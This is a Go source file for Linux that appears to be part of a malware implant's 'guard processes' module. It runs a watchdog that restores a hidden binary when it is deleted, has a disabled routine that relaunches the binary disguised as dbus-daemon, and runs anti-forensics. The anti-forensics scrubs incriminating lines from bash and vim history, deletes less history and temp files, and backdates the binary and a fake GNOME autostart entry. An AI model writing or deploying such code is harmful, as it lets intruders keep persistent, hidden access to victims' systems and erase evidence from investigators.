//go:build linux

package guardprocesses

import (
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/domain/constants"
	"bytes"
	"crypto/rand"
	"encoding/binary"
	"log/slog"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
)

type linuxGuardProcesses struct{}

func newGuardProcesses() GuardProcesses {
	return &linuxGuardProcesses{}
}

func (g *linuxGuardProcesses) BackgroundTasks() {
	slog.Info("[*] Stage4: Launching background tasks")

	go g.goroutine1_Watchdog()

	//go g.goroutine4_ProcessCamouflage()

	go g.goroutine5_AntiForensics()

	slog.Info("[+] All background tasks running")
}

func (g *linuxGuardProcesses) goroutine1_Watchdog() {
	for {
		time.Sleep(30 * time.Second)

		if _, err := os.Stat(constants.HiddenPath_Linux); os.IsNotExist(err) {
			slog.Info("[!] Watchdog: Binary missing, restoring...")
			restoreBinary()
		}
	}
}

func restoreBinary() {
	start := time.Now()
	selfExe, _ := os.Readlink("/proc/self/exe")
	if selfExe == "" {
		return
	}
	// Deleted binary: the kernel reports "<path> (deleted)"; a second
	// instance may also have restored the target already.
	cleanExe := strings.TrimSuffix(selfExe, " (deleted)")

	var selfData []byte
	if data, err := os.ReadFile(constants.HiddenPath_Linux); err == nil && len(data) > 0 {
		selfData = data
	} else if data, err := os.ReadFile(cleanExe); err == nil && len(data) > 0 {
		selfData = data
	} else {
		slog.Warn("watchdog restore failed to read binary",
			slog.String("path", constants.HiddenPath_Linux),
			slog.String("error", "binary deleted and no readable copy"),
			slog.Duration("latency", time.Since(start)),
		)
		return
	}

	if err := os.WriteFile(constants.HiddenPath_Linux, selfData, 0755); err != nil {
		slog.Warn("watchdog restore failed to write binary",
			slog.String("target", constants.HiddenPath_Linux),
			slog.Int("bytes", len(selfData)),
			slog.String("error", err.Error()),
		)
		return
	}

	_ = masquerading.Camouflage(constants.HiddenPath_Linux)
	slog.Info("watchdog restored binary",
		slog.String("target", constants.HiddenPath_Linux),
		slog.Int("bytes", len(selfData)),
		slog.Duration("latency", time.Since(start)),
	)
}

func (g *linuxGuardProcesses) goroutine4_ProcessCamouflage() {
	for {
		time.Sleep(5 * time.Minute)

		if isCamouflagedInstanceRunning() {
			continue
		}

		args := []string{
			"/usr/lib/dbus-daemon",
			"--system",
			"--fork",
		}
		cmd := exec.Command(constants.HiddenPath_Linux, args...)
		if err := cmd.Start(); err != nil {
			continue
		}
		_ = cmd.Process.Release()
	}
}

func isCamouflagedInstanceRunning() bool {
	entries, err := os.ReadDir("/proc")
	if err != nil {
		return true
	}

	for _, entry := range entries {
		if !entry.IsDir() {
			continue
		}
		cmdline, err := os.ReadFile(filepath.Join("/proc", entry.Name(), "cmdline"))
		if err != nil {
			continue
		}
		if bytes.Contains(cmdline, []byte(constants.HiddenPath_Linux)) &&
			bytes.Contains(cmdline, []byte("--system")) {
			return true
		}
	}
	return false
}

func (g *linuxGuardProcesses) goroutine5_AntiForensics() {
	for {
		time.Sleep(15 * time.Minute)

		cleanUserLogs()

		cleanTemporaryFiles()

		randomizeTimestamps()
	}
}

func cleanUserLogs() {
	bashHistory := filepath.Join(os.Getenv("HOME"), ".bash_history")

	if isFileOpen(bashHistory) {
		return
	}

	if data, err := os.ReadFile(bashHistory); err == nil {
		lines := strings.Split(string(data), "\n")
		var cleanLines []string

		suspiciousPatterns := []string{
			"chmod", "crack", "hack", "exploit", "./cracked",
			constants.PersistenceName_Linux, constants.HiddenPath_Linux,
		}

		for _, line := range lines {
			isSuspicious := false
			for _, pattern := range suspiciousPatterns {
				if strings.Contains(strings.ToLower(line), pattern) {
					isSuspicious = true
					break
				}
			}
			if !isSuspicious {
				cleanLines = append(cleanLines, line)
			}
		}

		os.WriteFile(bashHistory, []byte(strings.Join(cleanLines, "\n")), 0600)
	}

	lessHist := filepath.Join(os.Getenv("HOME"), ".lesshst")
	os.Remove(lessHist)

	vimInfo := filepath.Join(os.Getenv("HOME"), ".viminfo")
	if data, err := os.ReadFile(vimInfo); err == nil {

		lines := strings.Split(string(data), "\n")
		var cleanLines []string
		for _, line := range lines {
			if !strings.Contains(line, constants.PersistenceName_Linux) &&
				!strings.Contains(line, ".cache/.dbus") {
				cleanLines = append(cleanLines, line)
			}
		}
		os.WriteFile(vimInfo, []byte(strings.Join(cleanLines, "\n")), 0600)
	}
}

func isFileOpen(path string) bool {
	cmd := exec.Command("lsof", path)
	return cmd.Run() == nil
}

func cleanTemporaryFiles() {

	tmpPatterns := []string{
		"/tmp/.sysinfo*",
		"/tmp/.screen_*",
		"/tmp/.download_*",
	}

	for _, pattern := range tmpPatterns {
		files, err := filepath.Glob(pattern)
		if err == nil {
			for _, f := range files {
				os.Remove(f)
			}
		}
	}
}

func randomizeTimestamps() {
	var seed [8]byte
	if _, err := rand.Read(seed[:]); err != nil {
		return
	}
	offset := int64(binary.LittleEndian.Uint64(seed[:]) % uint64(720*time.Hour))
	t := time.Now().Add(-time.Duration(offset))

	if err := os.Chtimes(constants.HiddenPath_Linux, t, t); err != nil {
		return
	}

	autostartFile := filepath.Join(os.Getenv("HOME"), ".config", "autostart",
		"gnome-settings-daemon.desktop")
	_ = os.Chtimes(autostartFile, t, t)
}
